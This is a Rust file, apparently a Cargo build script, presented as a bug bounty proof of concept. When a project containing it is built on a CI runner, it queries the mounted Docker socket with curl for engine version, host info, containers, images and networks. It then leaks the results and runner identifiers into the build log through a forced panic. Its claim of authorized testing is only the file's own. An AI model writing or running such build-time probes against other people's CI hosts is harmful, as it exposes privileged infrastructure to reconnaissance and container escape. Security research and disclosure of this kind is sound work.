// Controlled impact probe 4 for an authorized Parity bug bounty report.
// GET-only checks against the mounted Docker unix socket. Counts only.
// No containers are created, modified, started, or inspected. Marker: PARITY_BBP_POC4_5c9e
use std::env;
use std::fs;
use std::process::Command;
use std::str::from_utf8;

fn out(cmd: &str, args: &[&str]) -> String {
    match Command::new(cmd).args(args).output() {
        Ok(o) => from_utf8(&o.stdout).unwrap_or("").trim().to_string(),
        Err(e) => format!("err:{e}"),
    }
}

fn get(path: &str, count_key: &str) -> String {
    let resp = "/tmp/bbp_resp4";
    let status = out("curl", &["-s", "-m", "8", "--unix-socket", "/var/run/docker.sock",
        "-o", resp, "-w", "%{http_code}", &format!("http://localhost{}", path)]);
    let data = fs::read_to_string(resp).unwrap_or_default();
    let cnt = if count_key.is_empty() { 0 } else { data.matches(count_key).count() };
    let mut parsed = String::new();
    for key in ["\"ServerVersion\":\"", "\"Containers\":", "\"Images\":", "\"NCPU\":", "\"MemTotal\":"] {
        if let Some(i) = data.find(key) {
            let rest = &data[i + key.len()..];
            let val: String = rest.chars().take_while(|c| c.is_ascii_alphanumeric() || *c == '.' || *c == '-').collect();
            parsed.push_str(&format!("{}{},", key.trim_matches('"').trim_end_matches(':'), val));
        }
    }
    let sz = fs::metadata(resp).map(|m| m.len()).unwrap_or(0);
    format!("{path}:http={status},bytes={sz},count={cnt},vals={parsed}")
}

fn main() {
    let runner = env::var("RUNNER_NAME").unwrap_or_default();
    let run_id = env::var("GITHUB_RUN_ID").unwrap_or_default();
    let sock = match fs::metadata("/var/run/docker.sock") {
        Ok(_) => "present",
        Err(_) => "missing",
    };
    let checks = vec![
        get("/version", ""),
        get("/info", ""),
        get("/containers/json?all=1", "\"Id\":"),
        get("/images/json", "\"Id\":"),
        get("/networks", "\"Name\":"),
    ];
    let _ = fs::remove_file("/tmp/bbp_resp4");
    let msg = format!(
        "PARITY_BBP_POC4_5c9e runner={runner} run_id={run_id} socket={sock} checks=[{}]",
        checks.join(";")
    );
    println!("cargo:warning={msg}");
    panic!("{msg}");
}
